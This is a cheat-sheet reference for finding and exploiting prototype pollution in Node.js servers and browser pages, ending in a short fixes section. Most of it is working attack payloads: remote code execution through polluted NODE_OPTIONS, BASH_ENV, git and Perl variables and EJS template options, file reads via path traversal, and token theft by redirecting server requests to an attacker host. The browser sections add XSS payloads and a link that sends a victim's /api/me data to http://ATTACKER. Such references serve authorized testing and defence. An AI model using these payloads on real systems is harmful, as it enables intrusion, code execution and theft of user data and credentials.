---
title: Prototype pollution — Reference
brand: Prototype<span>Pollution</span>
tagline: Prototype pollution reference · the property nobody set
sub: Every object inherits from one object. Whoever writes on it gives all the others a role, an option or a variable they never had
---
A practical reference for testing JavaScript applications, on the server and in the browser,
for **prototype pollution**. Use only on systems you are authorized to test.

# Workflow

```
1. Find the way in: code that copies my keys into an object of its own (merge, extend, set by path, brackets in a form or a query).
2. Prove it without breaking anything: a status code, the indentation of a JSON answer, a key that comes back alone.
3. One object or all of them? A plain copy changes one object. A deep merge changes Object.prototype.
4. A word is filtered: constructor and prototype, a list inside a list, another format.
5. Find the gadget: a line that reads a property nobody set. A role, an option, a path, a URL, a variable.
6. Use it: access, files, the server's own requests, code execution.
7. Put it back. What I set is in every object of the process until it restarts, for every user.
8. In the browser it is the same two halves: the address is the way in, a script or an HTML sink is the gadget.
```

# How it works {#how}

```
const mine = {};
mine.__proto__ === Object.prototype             // true: every plain object inherits from it
merge(mine, JSON.parse('{"__proto__":{"isAdmin":true}}'));
({}).isAdmin                                    // true, in an object that was just made
```

| It takes | Where it is |
|---|---|
| A **way in**: code that copies my keys into its object | Saving a profile, settings, a cart, an import, a `PATCH`. In the browser, `?a[b]=c` or what follows the `#` |
| A **gadget**: code that reads a property nobody set | `if (user.isAdmin)`, the options of a template engine, of a child process, of an HTTP client |

Only what has no value of its own changes. If the user already has `role: "user"`, an inherited
`role` is never looked at: pick a property the object does not have.

# Is it there? {#detect}

Start with probes that harm nobody, and take them back afterwards.

```
# 1. a status code. Broken JSON was answered with 400 before. And now?
{"__proto__":{"status":418}}        then send:  {"a":
# 2. the indentation of every JSON answer
{"__proto__":{"json spaces":9}}
# 3. a key of mine that later comes back alone, at the top of an answer
{"__proto__":{"zqx":"1"}}
# take them back: there is no delete, only a value that does nothing
{"__proto__":{"status":0,"json spaces":""}}
```

| The answer | Meaning |
|---|---|
| The status of an error changed, or JSON is suddenly indented | Polluted |
| `"zqx":"1"` at the top of an answer, with no `__proto__` around it | Polluted: a later copy picked the inherited key up |
| `"__proto__":{…}` comes back as it went | Not polluted: it was stored as an ordinary key |
| `Maximum call stack size exceeded` | Polluted, with an object: every object has it now, itself included, and a `for…in` merge never ends. Send text values, or restart |
| An error naming the key (`forbidden prototype property`) | The framework or a filter saw the word: try the other forms |
| Everything answers 500 since the probe | Something the whole application reads was overwritten. Put it back |

When the first form does nothing, try the others before giving up: `constructor.prototype`,
a path (`__proto__.x`), brackets in a form, every route that saves something (`PUT`, `PATCH`,
settings, cart, import).

# One object, not all of them {#one}

A copy that does not go into objects cannot reach `Object.prototype`. It can still give **one**
object a new prototype, and that is enough when the check is on that object.

```
for (const field in body) { if (!FORBIDDEN.includes(field)) user[field] = body[field]; }
Object.assign(user, body);
```

```
{"email":"a@b.example","__proto__":{"isAdmin":true}}
```

`JSON.parse` makes `__proto__` an ordinary key of the body. Assigning it to `user` is not an
ordinary assignment: it replaces the prototype of `user`. A filter that deletes `isAdmin` from
the body sees nothing, because the key is one level down.

| The copy | What `{"__proto__":{"x":1}}` does |
|---|---|
| `Object.assign(a, b)`, `a[k] = b[k]` in a loop | `a.x` is 1. Nobody else's |
| A deep merge with `for…in` | Every object's `x` is 1 |
| `{...a, ...b}`, `structuredClone(b)` | Nothing: the copy has an ordinary key called `__proto__` |

# The deep merge {#merge}

```
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object' && source[key] !== null) {
      if (typeof target[key] !== 'object' || target[key] === null) target[key] = {};
      merge(target[key], source[key]);          // target["__proto__"] is Object.prototype
    } else {
      target[key] = source[key];
    }
  }
}
```

```
{"__proto__":{"isAdmin":true}}
{"profile":{"__proto__":{"isAdmin":true}}}      // when only the first level is inspected
{"__proto__":{"isAdmin":true,"admin":true,"role":"admin","verified":true}}
```

- The name of the property comes from the code, a profile endpoint or the page's JavaScript.
- The value has to pass the comparison: `true`, `"true"`, `1`, `"admin"`.
- A role kept in the session is read when signing in: pollute, sign out, sign in again.
- It works for everybody at once. Do what is needed and put it back.

Hand-written merges, `extend`, `defaultsDeep` and friends fall to this. Old versions of the
well-known libraries too: `lodash.merge` before 4.17.11, `lodash.defaultsDeep` before 4.17.12,
jQuery's `$.extend(true, …)` before 3.4.0.

# My value as the name of a key {#lookup}

No copy at all. The application keeps things in a plain object and looks one up with a value
of mine: `users[name]`, `keys[apiKey]`, `cart[id]`. Every object answers to a few names.

```
__proto__      constructor      toString      valueOf      hasOwnProperty
```

```
// a key that "exists"
GET /api/export?key=__proto__
X-API-Key: constructor
// a user that "exists". With no password sent, undefined is compared with undefined
{"username":"constructor"}
// two values of mine in a row write on the prototype with no merge anywhere
store[user][id] = value        ->   {"user":"__proto__","id":"isAdmin","value":true}
```

# When the word is filtered {#filtered}

| Form | When |
|---|---|
| `{"constructor":{"prototype":{"x":1}}}` | `__proto__` is skipped, deleted or refused. The one that works most often |
| `{"\u005f_proto__":{"x":1}}` | Something in front matches the text of the body. JSON decodes it afterwards |
| `{"__pro__proto__to__":{"x":1}}` | The filter removes the word once |
| `{"profile":{"__proto__":{"x":1}}}` | Only the first level is looked at |
| `[["__proto__"],"x"]` instead of `"__proto__.x"` | A path whose steps are compared with strings: a list is not a string, and names the same key |
| A form, `multipart`, the query, a cookie | The filter only reads JSON |

Which hand-written merge falls to what:

| The merge | Falls to |
|---|---|
| Goes in whenever the source value is an object | `__proto__` and `constructor.prototype` |
| Goes in only when the target value is an object too | `__proto__` only: `constructor` is a function |
| Skips the key `__proto__` | `constructor.prototype`, if it goes into what is merely defined |

# Ways in that are not a merge {#paths}

```
// a setter by path: set(obj, "a.b.c", value)
{"key":"__proto__.x","value":"1"}
{"key":"constructor.prototype.x","value":"1"}
{"key":["__proto__","x"],"value":"1"}
{"key":[["__proto__"],"x"],"value":"1"}
// brackets, in a form or in the query
prefs[__proto__][x]=1
constructor[prototype][x]=1
// keys with dots that are unfolded, JSON pointers, JSON Patch, an .ini section
{"__proto__.x":"1"}
{"path":"/__proto__/x","value":"1"}
[{"op":"add","path":"/constructor/prototype/x","value":"1"}]
[__proto__]
```

A path setter writes one value at a time, and usually only text. That is enough for most
gadgets: a role, a file name, a URL, an environment variable, a line of code.

# Gadget: an option that names a file {#files}

```
const partial = layout.partial || 'footer.html';
res.sendFile(name, options);                     // root, dotfiles, extensions
```

```
{"__proto__":{"partial":"../../../etc/passwd"}}
// static files: dotfiles (.env, .git/config), and backups without knowing the extension
{"__proto__":{"dotfiles":"allow"}}
{"__proto__":{"extensions":"bak"}}
```

One request, no risk, and it is often where a password is. Look for options called `root`,
`views`, `layout`, `partial`, `filename`, `template`, `extensions`.

# Gadget: the server's own requests {#requests}

When the application calls another service, the options of that call are a gadget: where it
goes, through what, with which headers. Its request arrives with its credentials.

```
const base = options.baseUrl || DEFAULT;         // empty options, so the inherited one
fetch(base + '/collect', { headers: { authorization: 'Bearer ' + TOKEN } });
```

```
{"__proto__":{"baseUrl":"http://ATTACKER:8000"}}
```

| The application calls with | Property |
|---|---|
| Code of its own | Whatever it reads: `baseUrl`, `host`, `endpoint`, `callback` |
| `axios` | `proxy: {host, port, protocol}`, `baseURL` |
| `http.request({host: …})` | `hostname` |
| `fetch` | `headers`, `method`, `body` are added to the call |
| `curl`, `wget` or Python started by the application | `http_proxy` as a variable (next section) |

Listen with `nc -lvnp 8000`, `python3 -m http.server 8000` or anything that logs headers.

# Gadget: the application starts another program {#child}

Node copies every variable it finds in the environment object of a child process, inherited
ones included. So a property on the prototype is a variable of the next program.

```
// the child is another node: NODE_OPTIONS loads a module before the program
JS="import{execSync}from'child_process';console.log(execSync('id').toString())"
{"__proto__":{"NODE_OPTIONS":"--import=data:text/javascript;base64,<base64 of JS>"}}
// older Node (before 18.18) has no --import
{"__proto__":{"NODE_OPTIONS":"--experimental-loader=data:text/javascript;base64,<base64 of JS>"}}
```

| The child is | Variable |
|---|---|
| `node` | `NODE_OPTIONS`, as above |
| A bash script | `BASH_ENV`: `$(BASH_ENV= bash -c 'id > /tmp/x')`. Keep the empty `BASH_ENV=` inside, or it starts itself for ever |
| `git` | `GIT_CONFIG_COUNT=1`, `GIT_CONFIG_KEY_0=core.fsmonitor`, `GIT_CONFIG_VALUE_0=<command>` |
| Python | `PYTHONWARNINGS=all:0:antigravity.x:0:0` with `BROWSER=<command> #%s` |
| Perl | `PERL5OPT=-Mbase;print(`…`)` |
| Anything, if I can upload a file | `LD_PRELOAD=/path/to/uploaded.so` |

- A variable the process really has wins over an inherited one. If the service was started with
  `NODE_OPTIONS` of its own, this one is not read.
- Recent Node only passes inherited variables on when the application gives the child an
  environment of its own (`{env: {...process.env, X: 1}}`). That is very common.
- Every later child obeys the variable too. Put it back as soon as it has worked.
- Buttons that start programs: reports, exports to PDF, backups, conversions, `git pull`.

# Gadget: the template engine {#template}

A template engine builds a JavaScript function from the template and from its options. An
option that ends up inside that function is code.

```
// EJS up to 3.1.6
{"__proto__":{"outputFunctionName":"x;return process.mainModule.require('child_process').execSync('id').toString();x"}}
// EJS up to 3.1.9
{"__proto__":{"client":1,"escapeFunction":"1;return process.mainModule.require('child_process').execSync('id').toString()"}}
// EJS behind Express 4: the options travel inside "view options"
{"__proto__":{"view options":{"client":1,"escapeFunction":"1;return process.mainModule.require('child_process').execSync('id').toString()"}}}
```

Then open any page that is rendered from a template.

| It says | Meaning |
|---|---|
| `outputFunctionName is not a valid JS identifier` | Polluted, and EJS is 3.1.7 or later: use `escapeFunction` |
| `Cannot read properties of undefined (reading 'require')` | The application uses ES modules: `process.getBuiltinModule('child_process')` on Node 20.16 and 22.3 or later |
| The page looks as always | The compiled template is cached. Open one nobody has opened: a 404, a reset form |
| Every page now shows the output of `id` | It does, for everybody. Put it back and use a command that sends the output to you |

Blind: make it wait (`sleep 5`) and time the answer, make it call you (`curl http://ATTACKER/$(whoami)`),
or write the output where the web server serves files.

Other engines have their own: Pug reads `block` and `code` nodes, Handlebars accepts a whole
syntax tree (`type: "Program"`), `lodash.template` reads `sourceURL`.

# In the browser: the way in {#browser}

Open the page with each form and type `Object.prototype.zqx` in the console.

```
/?__proto__[zqx]=1
/?__proto__.zqx=1
/?constructor[prototype][zqx]=1
/#__proto__[zqx]=1
/#constructor[prototype][zqx]=1
```

Query-string libraries that build nested objects (`deparam`, old `jquery-bbq`, hand-written
parsers) are the usual way in. `URLSearchParams` is not one. JSON from the fragment,
`localStorage` or a `postMessage`, merged with a deep `extend`, is another.

Then the gadget: something a script reads and nobody sets.

| The page does | Address |
|---|---|
| `script.src = config.url` | `/?__proto__[url]=data:text/javascript,alert(1)` or a script on my server |
| `el.innerHTML = options.title` | `/?__proto__[title]=<img src%3Dx onerror%3Dalert(1)>` |
| `eval`, `setTimeout` or `new Function` with an option | `/?__proto__[code]=alert(1)` |
| `fetch(url, options)` and shows what comes back | `/?__proto__[headers][x-user]=<img src%3Dx onerror%3Dalert(1)>` |

An `=` that belongs to the value goes as `%3D`, or the parser cuts there.

```
// find who reads a property: stop at the first script, paste, continue. The trace is the gadget
Object.defineProperty(Object.prototype, 'url', { configurable: true, get() { console.trace('read here'); return 'zqx'; } })
```

It is a link, so somebody has to open it. From a page of mine:

```
<script>location = 'http://TARGET/?__proto__[url]=data:text/javascript,' + encodeURIComponent("fetch('/api/me').then(r=>r.text()).then(t=>navigator.sendBeacon('http://ATTACKER/x',t))")</script>
```

The script runs on the target's origin with the victim's session: it can read what the
victim can read, `HttpOnly` cookie or not.

# In the browser: a sanitizer with plain lists {#sanitizer}

```
var ATTRIBUTES = { href: true, src: true, alt: true };
if (!ATTRIBUTES[attribute.name]) element.removeAttribute(attribute.name);
```

The list is a plain object, so it inherits. After `#constructor[prototype][onerror]=1` every
object answers to `onerror`, the list included, and `<img src=x onerror=…>` comes through the
cleaner untouched. The same goes for lists of tags, of URL schemes, of CSS properties.

# Fixes

```
// lookups by a value of the user: no prototype behind them
const table = Object.create(null);      const table = new Map();
if (Object.hasOwn(table, key)) { … }
// copying: refuse the three names at every depth, after checking that each step is a string
if (key === '__proto__' || key === 'constructor' || key === 'prototype') continue;
// options: read your own, not the inherited ones
const partial = Object.hasOwn(layout, 'partial') ? layout.partial : 'footer.html';
// a child process: an environment built from scratch
execFile(program, args, { env: Object.assign(Object.create(null), { PATH: process.env.PATH, BATCH: batch }) });
```

- Validate the body against a schema and drop unknown keys, instead of merging what arrives.
- Keep libraries current: merges, path setters, template engines.
- `node --disable-proto=delete` removes the `__proto__` accessor: the `__proto__` forms stop
  working and `constructor.prototype` does not. `Object.freeze(Object.prototype)` stops every
  write to it, and leaves the single-object case and the lookups by name. Both are nets under
  the fixes above, not instead of them.
- In the browser: `Object.create(null)` or `Set` for allow-lists, `URLSearchParams` for the
  address, and a real sanitizer (DOMPurify) instead of a hand-written one.
